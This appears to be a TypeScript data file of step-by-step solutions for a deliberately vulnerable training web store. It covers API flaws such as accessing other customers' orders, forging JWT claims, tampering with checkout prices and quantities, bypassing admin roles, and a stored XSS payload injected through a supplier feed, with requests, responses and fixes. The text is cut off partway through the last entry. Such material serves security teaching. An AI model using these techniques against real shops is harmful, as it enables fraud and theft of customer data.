import {api07Walkthrough} from './Api07Walkthrough.js';
export type Solution={prerequisites:string[];steps:{title:string;explanation:string;request?:string;response?:string;expected:string}[];rootCause:string;remediation:string;afterFix:string};
export const solutions:Record<string,Solution>={
api01:{prerequisites:[],steps:[
{title:"Step 1. Authenticate as Alice",explanation:"Sign in to the store using Alice's demo credentials. Keep the access_token returned by the API for subsequent requests.",request:"POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\n  \"email\": \"alice@tech-store.com\",\n  \"password\": \"AliceDemo!2026\"\n}",response:"{\n  \"access_token\": \"<ALICE_TOKEN>\",\n  \"token_type\": \"Bearer\",\n  \"expires_in\": 3600,\n  \"user\": {\n    \"id\": 101,\n    \"email\": \"alice@tech-store.com\",\n    \"display_name\": \"Alice Morgan\",\n    \"role\": \"customer\"\n  }\n}",expected:"Alice receives a valid JWT. Her user.id is 101. The displayed token is a placeholder because its value is generated dynamically."},
{title:"Step 2. List Alice's orders",explanation:"Retrieve Alice's order history using the same endpoint as the storefront.",request:"GET /api/v1/orders HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"orders\": [\n    {\n      \"id\": 5001,\n      \"status\": \"confirmed\",\n      \"total\": \"29.00\",\n      \"created_at\": \"2026-01-01T00:00:00Z\"\n    }\n  ]\n}",expected:"With the initial lab data, Alice's order history contains order 5001."},
{title:"Step 3. View the details of your own order",explanation:"Open order 5001 from Alice's order history to establish the legitimate behavior of the order-detail endpoint.",request:"GET /api/v1/orders/5001 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"order\": {\n    \"id\": 5001,\n    \"customer_id\": 101,\n    \"status\": \"confirmed\",\n    \"total\": \"29.00\",\n    \"created_at\": \"2026-01-01T00:00:00Z\",\n    \"items\": [\n      {\n        \"id\": 1,\n        \"product_id\": 1002,\n        \"quantity\": 1,\n        \"name\": \"Wireless Mouse\",\n        \"price\": \"29.00\"\n      }\n    ]\n  }\n}",expected:"Order 5001 belongs to customer 101, matching the authenticated user."},
{title:"Step 4. Access another customer's order",explanation:"Keep Alice's JWT unchanged and modify only the order identifier, from 5001 to 5002. Check whether a consecutive order exists and who owns it.",request:"GET /api/v1/orders/5002 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"order\": {\n    \"id\": 5002,\n    \"customer_id\": 102,\n    \"status\": \"confirmed\",\n    \"total\": \"229.00\",\n    \"created_at\": \"2026-01-01T00:00:00Z\",\n    \"items\": [\n      {\n        \"id\": 2,\n        \"product_id\": 1003,\n        \"quantity\": 1,\n        \"name\": \"27-inch Monitor\",\n        \"price\": \"229.00\"\n      }\n    ]\n  }\n}",expected:"Order 5002 belongs to customer 102, but the server returns its details to user 101. This demonstrates BOLA."}],rootCause:"The server authenticates the caller when returning order details, but the database lookup uses only the order id and fails to compare it with the authenticated user's customer_id.",remediation:"Enforce object-level authorization on every order lookup: match both the requested order id and authenticated customer_id; return HTTP 403 or 404 when the customer does not own the order or lacks access.",afterFix:"With Alice's JWT, GET /api/v1/orders/5002 must return HTTP 403 or 404, while GET /api/v1/orders/5001 must still return her own order."},
api02:{prerequisites:[],steps:[
{title:"Step 1. Obtain Alice's JWT",explanation:"Sign in with Alice's demo credentials and keep the real JWT returned in access_token. The illustrative tokens in Step 3 are not substitutes for the newly issued token.",request:"POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\n  \"email\": \"alice@tech-store.com\",\n  \"password\": \"AliceDemo!2026\"\n}",response:"{\n  \"access_token\": \"<ALICE_TOKEN>\",\n  \"token_type\": \"Bearer\",\n  \"expires_in\": 3600,\n  \"user\": {\n    \"id\": 101,\n    \"email\": \"alice@tech-store.com\",\n    \"display_name\": \"Alice Morgan\",\n    \"role\": \"customer\"\n  }\n}",expected:"A signed JWT is issued for customer 101."},
{title:"Step 2. Read the legitimate order history",explanation:"With Alice's JWT unchanged, query the orders endpoint used by the storefront.",request:"GET /api/v1/orders HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"orders\": [\n    {\n      \"id\": 5001,\n      \"status\": \"confirmed\",\n      \"total\": \"29.00\",\n      \"created_at\": \"2026-01-01T00:00:00Z\"\n    }\n  ]\n}",expected:"Alice's order history includes order 5001 in the reset lab."},
{title:"Step 3. Decode, modify and re-encode the JWT",explanation:"Open the Step 2 request in Burp Suite Repeater and inspect the JWT using JWT Editor. Optionally use https://jwt.io/ to inspect its structure; never share real tokens or private keys. In the JWT editor, change only sub from \"101\" to \"102\", retain the other claims and apply the modified encoded token to the request. Do NOT use Sign or generate a new signature. If the extension changes the original signature, manually rebuild ORIGINAL_HEADER.BASE64URL(MODIFIED_PAYLOAD).ORIGINAL_SIGNATURE using the re-encoded middle segment without Base64URL padding. Confirm that only the middle JWT segment changed in the HTTP request. The complete JWT strings below use a fictional signing key and are illustrative, not valid store tokens; use the newly issued JWT from the lab.",request:"ILLUSTRATIVE EXAMPLE — DO NOT SEND TO THE STORE\n\nOriginal JWT:\neyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDEiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg\n\nDecoded header:\n{\n  \"alg\": \"HS256\",\n  \"typ\": \"JWT\"\n}\n\nOriginal decoded payload:\n{\n  \"sub\": \"101\",\n  \"role\": \"customer\",\n  \"iss\": \"super-insecure-tech-store\",\n  \"aud\": \"tech-store-api\",\n  \"iat\": 1795892400,\n  \"exp\": 1795896000\n}\n\nModified payload:\n{\n  \"sub\": \"102\",\n  \"role\": \"customer\",\n  \"iss\": \"super-insecure-tech-store\",\n  \"aud\": \"tech-store-api\",\n  \"iat\": 1795892400,\n  \"exp\": 1795896000\n}\n\nRe-encoded JWT with the ORIGINAL SIGNATURE (do not re-sign):\neyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDIiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg\n\nFor the lab, replace Authorization: Bearer <ALICE_TOKEN> in the request\nwith Authorization: Bearer <MODIFIED_JWT> built from the real issued token.",expected:"The test JWT contains sub=102 and preserves the first and third segments of Alice's original token. Because the payload changed, the original signature is no longer valid. The illustrated JWT may have expired and must not be used to test the API."},
{title:"Step 4. Request orders with the tampered token",explanation:"Send the modified JWT to the order-history endpoint used by the storefront.",request:"GET /api/v1/orders HTTP/1.1\nAuthorization: Bearer <MODIFIED_JWT>",response:"{\n  \"orders\": [\n    {\n      \"id\": 5002,\n      \"status\": \"confirmed\",\n      \"total\": \"229.00\",\n      \"created_at\": \"2026-01-01T00:00:00Z\"\n    }\n  ]\n}",expected:"The API responds with HTTP 200 and returns Bob's order 5002 despite the invalid JWT signature."},
{title:"Step 5. Compare against a protected endpoint",explanation:"Send exactly the same modified JWT to the account endpoint to compare JWT signature validation.",request:"GET /api/v1/account HTTP/1.1\nAuthorization: Bearer <MODIFIED_JWT>",response:"{\n  \"error\": \"Unauthorized\"\n}",expected:"The API responds with HTTP 401. This contrast confirms that JWT signature verification is missing only from the order-history endpoint."}],rootCause:"The actual GET /api/v1/orders handler decodes JWT claims without verifying the token signature, so it trusts a forged sub. Other endpoints, including /api/v1/account, verify the signature correctly.",remediation:"Use the same cryptographic JWT verifier across GET /api/v1/orders and every protected endpoint, validating signature, issuer, audience and token expiration.",afterFix:"A JWT with a modified payload and invalid signature must return HTTP 401 from GET /api/v1/orders. A valid JWT for Alice must still return only her own orders."},
api03:{prerequisites:[],steps:[
{title:"Step 1. Inspect Alice's cart",explanation:"Sign in as Alice and inspect her shopping cart. In the initial lab state, it contains one USB-C Hub (product 1001) priced at USD 39.00. The response shows the complete cart object in the initial state.",request:"GET /api/v1/cart HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"cart\": {\n    \"items\": [\n      {\n        \"id\": 8001,\n        \"product_id\": 1001,\n        \"name\": \"USB-C Hub\",\n        \"quantity\": 1,\n        \"stock\": 15,\n        \"is_limited_edition\": 0,\n        \"max_per_customer\": null,\n        \"price\": \"39.00\"\n      }\n    ],\n    \"total\": \"39.00\"\n  }\n}",expected:"The cart belongs to Alice and contains product 1001 with quantity 1, unit price 39.00 and total USD 39.00."},
{title:"Step 2. Intercept the checkout request",explanation:"Select Alice's payment method and capture the checkout request with Burp Suite. In the reset lab, the demo payment method ID is 1; confirm it in the UI or via GET /api/v1/account/payment-methods before submitting a purchase. Send this request to Repeater without completing checkout in the browser. If your cart contains different items, use their actual IDs and quantities.",request:"POST /api/v1/cart/checkout HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"payment_method_id\": 1,\n  \"items\": [\n    {\n      \"product_id\": 1001,\n      \"quantity\": 1\n    }\n  ]\n}",expected:"The legitimate request specifies only product and quantity; the client should not be authorized to set the price. The purchase is not confirmed until the request is sent."},
{title:"Step 3. Tamper with the price during checkout",explanation:"In Burp Suite Repeater, add only price: 0.01 to the checkout item without changing product_id or quantity. Send the request once: a successful checkout records an order, reduces stock and empties the cart. Order 5003 is the expected ID with reset data; otherwise use the order_id returned by your response.",request:"POST /api/v1/cart/checkout HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"payment_method_id\": 1,\n  \"items\": [\n    {\n      \"product_id\": 1001,\n      \"quantity\": 1,\n      \"price\": 0.01\n    }\n  ]\n}",response:"{\n  \"order_id\": 5003,\n  \"status\": \"confirmed\",\n  \"items\": [\n    {\n      \"product_id\": 1001,\n      \"name\": \"USB-C Hub\",\n      \"quantity\": 1,\n      \"price\": \"0.01\",\n      \"subtotal\": \"0.01\"\n    }\n  ],\n  \"total\": \"0.01\",\n  \"payment\": {\n    \"brand\": \"Visa\",\n    \"last4\": \"4242\",\n    \"status\": \"simulated\"\n  }\n}",expected:"HTTP 201. The API trusts Alice's supplied price and confirms an order for USD 0.01 instead of the legitimate USD 39.00."},
{title:"Step 4. Verify the stored order",explanation:"Retrieve the confirmed order using the order_id from the previous step. The creation date is dynamic; <CREATED_AT> represents the ISO 8601 value returned by the server. Order and line-item IDs can vary if purchases already exist in the database.",request:"GET /api/v1/orders/5003 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",response:"{\n  \"order\": {\n    \"id\": 5003,\n    \"customer_id\": 101,\n    \"status\": \"confirmed\",\n    \"total\": \"0.01\",\n    \"created_at\": \"<CREATED_AT>\",\n    \"items\": [\n      {\n        \"id\": 3,\n        \"product_id\": 1001,\n        \"quantity\": 1,\n        \"name\": \"USB-C Hub\",\n        \"price\": \"0.01\"\n      }\n    ]\n  }\n}",expected:"The server returns Alice's order with the item priced at 0.01, confirming that the tampered amount was persisted in the database, not merely reflected in the checkout response."}],rootCause:"POST /api/v1/cart/checkout accepts the client-supplied price property inside items and uses it to calculate and store the order total. The customer can control a sensitive property that should be set exclusively by the server.",remediation:"Reject unexpected properties in the checkout request schema and calculate prices and totals exclusively from trusted server-side product data. Never accept a client-supplied unit price.",afterFix:"When price: 0.01 is supplied, checkout must either reject the property or ignore it and calculate USD 39.00 for product 1001. A legitimate checkout without the property must continue to work."},
api04:{
  "prerequisites": [
    "Isolated training environment on port 8090",
    "Shop Admin credentials and Burp Repeater",
    "Resource Monitor at /monitor; record response time and bytes"
  ],
  "steps": [
    {
      "title": "Step 1. Authenticate and establish the resource baseline",
      "explanation": "Sign in as Shop Admin. Open /monitor in the admin interface and observe CPU, RAM and latency before generating additional traffic. The metrics are live and vary by host.",
      "request": "POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\"email\":\"admin@tech-store.com\",\"password\":\"AdminDemo!2026\"}\n\nGET /api/v1/admin/monitor/metrics HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"cpu\":2.5,\"ram\":48.2,\"latency\":7}",
      "expected": "HTTP 200 with numeric cpu, ram and latency readings (illustrative numbers shown). Record the actual baseline values; do not treat these example measurements as guarantees."
    },
    {
      "title": "Step 2. Measure a normal catalog request",
      "explanation": "Request the default-sized catalog page in Burp Repeater. Record response duration and size and compare them with the monitor readings.",
      "request": "GET /api/v1/products?limit=10 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"status\":200,\"total\":40000,\"limit\":10,\"offset\":0,\"has_more\":true,\"diagnostics\":{\"latency_ms\":1}}",
      "expected": "HTTP 200 with 10 products and total 40000 in the reset lab. The JSON excerpt omits product records; latency_ms is illustrative. Note elapsed time and bytes before expanding the request."
    },
    {
      "title": "Step 3. Increase the allowed response size",
      "explanation": "Change only the pagination limit in the same request from 10 to 1000; do not simultaneously increase concurrency. Compare results to the baseline.",
      "request": "GET /api/v1/products?limit=1000 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"status\":200,\"total\":40000,\"limit\":1000,\"offset\":0,\"has_more\":true,\"diagnostics\":{\"latency_ms\":5}}",
      "expected": "HTTP 200 with 1000 product records. The excerpt omits products and shows an illustrative latency. The larger response documents unbounded client-controlled page size, not necessarily resource exhaustion."
    },
    {
      "title": "Step 4. Observe the search workload and compare metrics",
      "explanation": "Run a product search with a large page size, then optionally repeat it in a small batch of up to four parallel requests. Compare actual response time, bytes, CPU, RAM and latency before/during/after the batch. Stop after capturing sufficient evidence.",
      "request": "GET /api/v1/products/search?q=keyboard&limit=1000 HTTP/1.1\n\nGET /api/v1/admin/monitor/metrics HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>",
      "expected": "Search responds HTTP 200, and monitoring shows the actual cost of the requests. Report any observed change; increased resource usage or slowdown is environment-dependent and must not be invented."
    }
  ],
  "rootCause": "Catalog listing and search accept very large client-supplied page sizes and search workloads without a strict server-enforced resource budget.",
  "remediation": "Enforce a maximum page size, query cost and execution time budgets, appropriate request throttling and resource monitoring.",
  "afterFix": "A request above the page-size cap must be rejected (e.g., HTTP 422) or bounded to an explicit documented maximum. Controlled repeated search requests must remain within defined resource and rate limits."
},
api05:{
  "prerequisites": [
    "Shop Admin and Alice demo credentials",
    "Burp Repeater; reset the lab to restore seeded stock if necessary",
    "Product 1000 (Mechanical Keyboard)"
  ],
  "steps": [
    {
      "title": "Step 1. Read the product and establish its original stock",
      "explanation": "Sign in as Alice to obtain <ALICE_TOKEN>. Retrieve product 1000 and record the current stock; the reset database starts with stock 20.",
      "request": "GET /api/v1/products/1000 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1000,\"name\":\"Mechanical Keyboard\",\"stock\":20,\"price\":\"89.00\"}}",
      "expected": "HTTP 200. Product 1000 has stock 20 immediately after Reset Lab Data; the response excerpt shows the relevant fields only."
    },
    {
      "title": "Step 2. Identify the privileged inventory operation",
      "explanation": "Sign in as Shop Admin and navigate to Products Management. Capture the request the editor uses to update stock and send it to Burp Repeater, without committing the admin change. Compare the role required for product management with Alice’s customer role.",
      "request": "PATCH /api/v1/products/1000 HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>\nContent-Type: application/json\n\n{\"stock\":50}",
      "expected": "The management UI uses PATCH /api/v1/products/1000 to edit inventory. The example illustrates a legitimate administrator request; do not send it before reproducing the customer-only bypass."
    },
    {
      "title": "Step 3. Repeat the administrative operation with Alice’s JWT",
      "explanation": "Keep the same HTTP method, path and JSON body but replace the Authorization value with Alice’s unmodified customer token.",
      "request": "PATCH /api/v1/products/1000 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\"stock\":50}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1000,\"name\":\"Mechanical Keyboard\",\"stock\":50,\"price\":\"89.00\"}}",
      "expected": "HTTP 200 instead of HTTP 403. The product-update endpoint checks for a valid login but does not enforce the administrator role."
    },
    {
      "title": "Step 4. Verify the unauthorized inventory change",
      "explanation": "Retrieve the product without privileged credentials and compare its stock to the baseline from Step 1.",
      "request": "GET /api/v1/products/1000 HTTP/1.1",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":1000,\"name\":\"Mechanical Keyboard\",\"stock\":50,\"price\":\"89.00\"}}",
      "expected": "The persisted stock changes from 20 to 50 despite the update coming from a customer. The examples show relevant response fields only."
    }
  ],
  "rootCause": "The product PATCH handler validates the JWT but passes authenticated customer identities to the inventory-update operation without an administrator role check.",
  "remediation": "Enforce function-level authorization in the API handler and operation layer; reject non-administrators before applying any database update.",
  "afterFix": "Using Alice’s JWT, PATCH /api/v1/products/1000 with {\"stock\":50} must return HTTP 403, and a subsequent GET must show the stock unchanged. A real Shop Admin must still be able to update inventory."
},
api06:{"prerequisites":["JWT de Alice (customer) y Burp Suite Repeater","Producto 1006 sin compras previas de Alice y con stock disponible","Vaciar el carrito de Alice de otros productos antes de interceptar el checkout; usar Reset Lab Data si corresponde"],"steps":[{"title":"Step 1. Confirm the purchase restriction","explanation":"Sign in as Alice and retrieve product 1006 (Limited Edition Keyboard). Before repeating the test, use Reset Lab Data if Alice already purchased this item. The initial database has 5 units in stock and a limit of one unit per customer.","request":"GET /api/v1/products/1006 HTTP/1.1","response":"{\n  \"product\": {\n    \"id\": 1006,\n    \"name\": \"Limited Edition Keyboard\",\n    \"description\": \"Limited to one per customer\",\n    \"price\": \"149.00\",\n    \"stock\": 5,\n    \"is_limited_edition\": 1,\n    \"max_per_customer\": 1\n  }\n}","expected":"HTTP 200. The product is limited edition and max_per_customer equals 1. The sample response displays the relevant fields; the API may also return image_path."},{"title":"Step 2. Verify cart enforcement and prepare checkout","explanation":"With Alice's cart empty, attempt to add 2 units and observe that the backend enforces the limit. Then add only 1 unit, open the cart and select her payment method. If the cart contains a preloaded USB-C Hub, remove it first to isolate product 1006.","request":"POST /api/v1/cart/items HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"product_id\": 1006,\n  \"quantity\": 2\n}\n\nHTTP/1.1 422 Unprocessable Content\n\n{\n  \"error\": \"Limited edition purchase limit\"\n}\n\nPOST /api/v1/cart/items HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"product_id\": 1006,\n  \"quantity\": 1\n}","expected":"Adding quantity: 2 returns HTTP 422. Adding quantity: 1 returns HTTP 200 and leaves one unit in the cart. No purchase has been completed yet."},{"title":"Step 3. Tamper with quantity during checkout","explanation":"In the cart, select the payment method and capture the confirmation request with Burp Suite Intercept enabled. The legitimate request contains quantity: 1. Send it to Repeater and change only items[0].quantity to 2. Do not complete the legitimate checkout first: it would confirm the order, reduce stock and empty the cart. Payment method ID 1 belongs to Alice in the reset data; if it differs, query GET /api/v1/account/payment-methods.","request":"POST /api/v1/cart/checkout HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>\nContent-Type: application/json\n\n{\n  \"payment_method_id\": 1,\n  \"items\": [\n    {\n      \"product_id\": 1006,\n      \"quantity\": 2\n    }\n  ]\n}","response":"{\n  \"order_id\": 5003,\n  \"status\": \"confirmed\",\n  \"items\": [\n    {\n      \"product_id\": 1006,\n      \"name\": \"Limited Edition Keyboard\",\n      \"quantity\": 2,\n      \"price\": \"149.00\",\n      \"subtotal\": \"298.00\"\n    }\n  ],\n  \"total\": \"298.00\",\n  \"payment\": {\n    \"brand\": \"Visa\",\n    \"last4\": \"4242\",\n    \"status\": \"simulated\"\n  }\n}","expected":"HTTP 201. With reset data, order 5003 records two units for USD 298.00. The order_id may differ. The limit was checked using quantity 1 stored in the cart, but the order used quantity 2 from the request body."},{"title":"Step 4. Verify the exceeded purchase limit","explanation":"Using Alice's original JWT, query the limited-edition purchase counter. Compare the purchased quantity against max_per_customer from Step 1. You can also query GET /api/v1/orders/<ORDER_ID> with the ID returned by checkout.","request":"GET /api/v1/account/limited-purchases HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>","response":"{\n  \"purchases\": [\n    {\n      \"product_id\": 1006,\n      \"purchased\": 2\n    }\n  ]\n}","expected":"HTTP 200. purchased: 2 confirms that Alice acquired two units of product 1006 despite the commercial limit of one per customer."}],"rootCause":"Checkout checks the per-customer purchase limit against the quantity stored in the SQLite cart, but then uses items[].quantity from the request body to create the order and reduce stock. For limited-edition items, the modified quantity is checked only against stock and generic limits, without rechecking max_per_customer against the effective quantity.","remediation":"Use only server-authorized cart quantities, or revalidate the effective client-supplied quantity against purchase history and max_per_customer within the checkout transaction. Preserve stock checks and cart locking. Do not trust other sensitive properties such as price (API03).","afterFix":"Checkout must return HTTP 409 or 422 when a quantity would exceed max_per_customer. It must not create an order or reduce stock. A legitimate single-unit purchase must still succeed."},
api07:api07Walkthrough,
api08:{
  "prerequisites": [
    "Alice customer JWT from the demo login",
    "Order-details API and Burp Repeater",
    "Seeded order 5001 or another valid order"
  ],
  "steps": [
    {
      "title": "Step 1. Authenticate as Alice",
      "explanation": "Sign in using Alice’s demo account and copy the current access_token. This token is required: the vulnerable endpoint is not accessible without authentication.",
      "request": "POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\"email\":\"alice@tech-store.com\",\"password\":\"AliceDemo!2026\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"access_token\":\"<ALICE_TOKEN>\",\"token_type\":\"Bearer\",\"expires_in\":3600}",
      "expected": "Alice receives a valid JWT. The response excerpt omits the user object and replaces the actual dynamic JWT with a placeholder."
    },
    {
      "title": "Step 2. Confirm legitimate order-detail behavior",
      "explanation": "With Alice’s JWT, request a real order ID before modifying the input. In the initial data order 5001 belongs to Alice.",
      "request": "GET /api/v1/orders/5001 HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"order\":{\"id\":5001,\"customer_id\":101,\"status\":\"confirmed\",\"total\":\"29.00\"}}",
      "expected": "HTTP 200 and Alice’s order details. The excerpt omits the creation timestamp and items array; this is the normal baseline."
    },
    {
      "title": "Step 3. Trigger verbose error diagnostics with a simple ID",
      "explanation": "In Burp Repeater, replace only the numeric order identifier with abc; keep Alice’s JWT unchanged.",
      "request": "GET /api/v1/orders/abc HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",
      "response": "HTTP/1.1 500 Internal Server Error\nContent-Type: application/json\n\n{\"error\":\"Database query failed\",\"detail\":\"<DATABASE_EXCEPTION>\",\"stack\":\"<RUNTIME_STACK_TRACE>\",\"query\":\"SELECT id,customer_id,total_cents FROM orders WHERE id = ? AND (\",\"source\":\"apps/api/src/api8.ts\",\"parameter\":\"abc\"}",
      "expected": "HTTP 500 rather than a minimal 400. The response includes a database exception, SQL text, stack trace and internal path. The detail and stack placeholders stand for environment-dependent strings."
    },
    {
      "title": "Step 4. Confirm the information disclosure",
      "explanation": "Inspect each returned JSON field and identify database table/column names from query, internal source filename from source, and server execution details from stack. This is verbose error disclosure; it does not demonstrate SQL injection.",
      "request": "GET /api/v1/orders/abc HTTP/1.1\nAuthorization: Bearer <ALICE_TOKEN>",
      "expected": "The same malformed request reproducibly exposes internal diagnostics to an ordinary authenticated customer. The client should not receive SQL, stack traces or source paths."
    }
  ],
  "rootCause": "When an authenticated caller supplies an invalid order ID, the intentionally vulnerable handler executes an invalid database query and serializes the resulting exception, SQL and stack trace into the HTTP response.",
  "remediation": "Validate order IDs at the API boundary and return generic HTTP 400 errors. Log technical exception details internally without exposing query strings, stack traces or source code paths to clients.",
  "afterFix": "GET /api/v1/orders/abc with a valid Alice JWT must return HTTP 400 and a minimal body such as {\"error\":\"Invalid order ID\"}, with no query, stack, source or detail fields. Valid IDs must still work."
},
api09:{
  "prerequisites": [
    "Super Insecure Tech Store storefront at /shop",
    "Chrome DevTools Sources, a JavaScript Beautifier, and Burp Repeater",
    "No login required to access the vulnerable alternative route"
  ],
  "steps": [
    {
      "title": "Step 1. Discover the alternative orders API in JavaScript",
      "explanation": "Open /shop, press F12, and locate the main bundle under Sources > /assets/ (index-<hash>.js). Pretty-print it or use a JavaScript Beautifier. Search for the general keyword orders, then inspect the discovered API references; do not search for a path you have not yet learned.",
      "request": "JavaScript source search: orders",
      "response": "orders: \"/api/v1/orders\",\nordersV2: \"/api/v2/orders-test\"",
      "expected": "The bundle references both the supported /api/v1/orders route and the undocumented /api/v2/orders-test route. The snippet represents the relevant source reference; bundling may rename local variables."
    },
    {
      "title": "Step 2. Confirm the documented endpoint requires authentication",
      "explanation": "In Burp Repeater, call the primary orders API without an Authorization header.",
      "request": "GET /api/v1/orders HTTP/1.1\nHost: 10.10.10.10:8090",
      "response": "HTTP/1.1 401 Unauthorized\nContent-Type: application/json\n\n{\"error\":\"Unauthorized\"}",
      "expected": "HTTP 401. The supported customer order-history API requires a token."
    },
    {
      "title": "Step 3. Call the undocumented version without a token",
      "explanation": "Change the path to the v2 endpoint found in JavaScript. Do not include Authorization or a session cookie.",
      "request": "GET /api/v2/orders-test HTTP/1.1\nHost: 10.10.10.10:8090",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"orders\":[{\"id\":5002,\"customer_id\":102,\"status\":\"confirmed\",\"total\":\"229.00\",\"created_at\":\"2026-01-01T00:00:00Z\",\"customer\":{\"id\":102,\"name\":\"Bob Wilson\",\"email\":\"bob@tech-store.com\"},\"items\":[{\"product_id\":1003,\"name\":\"27-inch Monitor\",\"quantity\":1,\"unit_price\":\"229.00\",\"subtotal\":\"229.00\"}],\"payment\":null},{\"id\":5001,\"customer_id\":101,\"status\":\"confirmed\",\"total\":\"29.00\",\"created_at\":\"2026-01-01T00:00:00Z\",\"customer\":{\"id\":101,\"name\":\"Alice Morgan\",\"email\":\"alice@tech-store.com\"},\"items\":[{\"product_id\":1002,\"name\":\"Wireless Mouse\",\"quantity\":1,\"unit_price\":\"29.00\",\"subtotal\":\"29.00\"}],\"payment\":null}]}",
      "expected": "HTTP 200 without authentication. In the reset lab the response includes Alice and Bob’s orders; if further purchases exist, the same array includes every stored order, newest first."
    },
    {
      "title": "Step 4. Verify excessive information and lack of inventory control",
      "explanation": "Inspect customer, items and payment for records belonging to different customer_id values. Compare this response to the protected v1 listing. For newly paid orders, payment contains only fictional masked metadata; seeded orders have payment:null.",
      "request": "GET /api/v2/orders-test HTTP/1.1\nHost: 10.10.10.10:8090",
      "expected": "The unmanaged endpoint leaks all customers’ order histories, names, emails, purchased items, quantities, prices and any available masked payment brand/last4/status. It is absent from the official Swagger API inventory."
    }
  ],
  "rootCause": "A published experimental v2 endpoint is missing from the managed API inventory, requires no authentication or customer-level authorization, and returns all orders with unnecessary customer and purchase details.",
  "remediation": "Inventory all API versions and published endpoints. Retire obsolete/experimental routes; otherwise apply consistent JWT verification, customer-scoped authorization and data minimization.",
  "afterFix": "GET /api/v2/orders-test without an Authorization header must return HTTP 404 if retired or HTTP 401 if protected. A retained route must return only orders the authenticated customer can access, omitting unnecessary personal/payment metadata."
},
api10:{
  "prerequisites": [
    "Reset Lab Data if supplier product 1101 was already modified",
    "Meridian Supply demo portal on port 8091 (admin/admin)",
    "Shop Admin login and Integrations panel on port 8090",
    "Product Wireless Headphones: supplier SUP-1002, store ID 1101"
  ],
  "steps": [
    {
      "title": "Step 1. Insert HTML into the supplier description",
      "explanation": "Open http://10.10.10.10:8091/supplier/login and sign in as admin/admin. Locate Wireless Headphones, replace only its description with the proof-of-concept HTML and save; keep price at 79.99. You can inspect the equivalent PATCH from the supplier portal in Burp.",
      "request": "PATCH /supplier/products/SUP-1002 HTTP/1.1\nHost: 10.10.10.10:8091\nCookie: meridian_session=<SUPPLIER_SESSION>\nContent-Type: application/json\n\n{\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"product\":{\"id\":\"SUP-1002\",\"name\":\"Wireless Headphones\",\"price\":\"79.99\",\"description\":\"<img src=x onerror=alert(1)>\",\"version\":2}}",
      "expected": "The supplier saves a newer product revision; version 2 is illustrative for a freshly reset lab. The response excerpt omits image_url and timestamps. The store has not synchronized it yet."
    },
    {
      "title": "Step 2. Identify the supplier revision awaiting import",
      "explanation": "Sign in to Super Insecure Tech Store as Shop Admin, open /integrations and select Refresh pending. Alternatively capture its authenticated API call.",
      "request": "GET /api/v1/admin/integrations/supplier/pending HTTP/1.1\nHost: 10.10.10.10:8090\nAuthorization: Bearer <ADMIN_TOKEN>",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"pending\":[{\"id\":\"SUP-1002\",\"name\":\"Wireless Headphones\",\"description\":\"<img src=x onerror=alert(1)>\",\"price\":\"79.99\",\"version\":2}]}",
      "expected": "The pending list includes SUP-1002 because its supplier revision is newer than the version imported by the store. The excerpt omits optional metadata."
    },
    {
      "title": "Step 3. Import the supplier-controlled description",
      "explanation": "In Integrations click Update Pending Products. Observe the API request with Burp: the store retrieves data from the third-party feed and persists the modified description without sanitizing it.",
